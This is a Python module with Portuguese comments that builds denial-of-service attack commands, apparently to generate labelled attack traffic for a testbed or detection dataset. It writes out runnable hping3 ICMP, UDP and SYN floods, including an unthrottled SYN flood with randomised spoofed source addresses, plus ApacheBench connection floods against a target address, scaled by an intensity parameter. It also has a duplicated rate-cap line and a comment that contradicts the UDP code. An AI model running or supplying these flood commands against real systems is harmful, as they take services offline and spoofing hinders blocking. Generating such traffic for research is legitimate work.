"""Comandos de ataque do v2: a intensidade ι escala a taxa pedida.

ι é relativa à capacidade do gargalo do caminho do atacante até o serviço:
  * volumétricos (ICMP, UDP): taxa de bits = ι × capacidade, convertida em pps;
  * SYN: ι × 500 pps (o SYN flood não limita banda; escala a pressão de estado);
  * TCP / HTTP / POST / STRESS: ι × nº de conexões base do v1 (200/100/100/200).
Com vários alvos a taxa total é dividida entre eles. A taxa PEDIDA é gravada no
cenário (`requested`); a ALCANÇADA fica em `delivered_packets` do ground truth,
e `scripts/smoke_v2.py` mede a razão entre as duas antes da coleta.
"""


import sys

ATTACK_TYPES = ("ICMP", "SYN", "TCP", "UDP", "HTTP", "POST", "STRESS")
IOTA_LEVELS = (0.5, 1.0, 2.0, 4.0)
MAX_PPS = 20000             # teto total de pacotes/s por atacante (subido de 8000)
VOLUMETRIC_BYTES = 1400
SYN_BASE_PPS = 2000         # subido de 500: mais pressão de estado no SYN
BASE_CONNECTIONS = {"TCP": 200, "HTTP": 100, "POST": 100, "STRESS": 200}
MAX_CONNECTIONS = 1000      # subido de 800; exige `ulimit -n 4096` no shell do ataque


def requested(kind, iota, capacity_mbps, victims=1):
    """Taxa pedida POR ALVO: {'pps': float} ou {'connections': int}."""
    kind = kind.upper()
    if kind not in ATTACK_TYPES:
        raise ValueError(f"Tipos suportados: {', '.join(ATTACK_TYPES)}")
    victims = max(1, victims)
    if kind in ("ICMP", "UDP"):
        pps = iota * capacity_mbps * 1e6 / (8 * VOLUMETRIC_BYTES)
        pps = min(pps, 0.8 * capacity_mbps * 1e6 / (8 * VOLUMETRIC_BYTES))  # capa em 80% da capacidade
        pps = min(pps, 0.8 * capacity_mbps * 1e6 / (8 * VOLUMETRIC_BYTES))  # capa em 80% da capacidade: deixa banda para o trafego legitimo
        return {"pps": max(20.0, min(pps, MAX_PPS) / victims)}
    if kind == "SYN":
        return {"pps": max(20.0, min(iota * SYN_BASE_PPS, MAX_PPS) / victims)}
    total = min(MAX_CONNECTIONS, round(BASE_CONNECTIONS[kind] * iota))
    return {"connections": max(10, total // victims)}


def command(kind, vip, iota, capacity_mbps, victims, tools, body=None):
    """argv do ataque a `vip`. `tools`: caminho de conn_flood.py; `body`: arquivo do POST."""
    kind = kind.upper()
    rate = requested(kind, iota, capacity_mbps, victims)

    # ICMP: troca ping por hping3 --icmp --flood (sem -i, manda o mais rápido possível).
    # Se precisar manter taxa controlada para o smoke_v2 (delivered/requested),
    # use: ["hping3", "--icmp", "-d", str(VOLUMETRIC_BYTES),
    #       "-i", f"u{int(1e6 / rate['pps'])}", vip]
    if kind == "ICMP":
        return ["hping3", "--icmp", "-d", str(VOLUMETRIC_BYTES), "-i", f"u{int(1e6 / rate['pps'])}", vip]

    # SYN: --flood + --rand-source (falsifica origem, dificulta bloqueio).
    # Para manter taxa controlada: troque "--flood" por "-i", f"u{int(1e6 / rate['pps'])}".
    if kind == "SYN":
        return ["hping3", "-S", "--flood", "--rand-source", "-p", "80", vip]

    # UDP: --flood no lugar de -i controlado.
    if kind == "UDP":
        return ["hping3", "--udp", "-p", "80", "-d", str(VOLUMETRIC_BYTES), "-i", f"u{int(1e6 / rate['pps'])}", vip]

    n = str(rate["connections"])

    # TCP: troca conn_flood.py (threading Python, limitado pelo GIL) por ab em C
    # com concorrência n. Se quiser manter conn_flood.py, reverta esta linha.
    if kind == "TCP":
        return ["ab", "-q", "-n", "1000000", "-c", n, f"http://{vip}/"]

    base = ["ab", "-q", "-n", "1000000", "-c", n]
    if kind == "POST":
        return base + ["-p", str(body), "-T", "application/x-www-form-urlencoded", f"http://{vip}/"]
    return base + [f"http://{vip}/"]
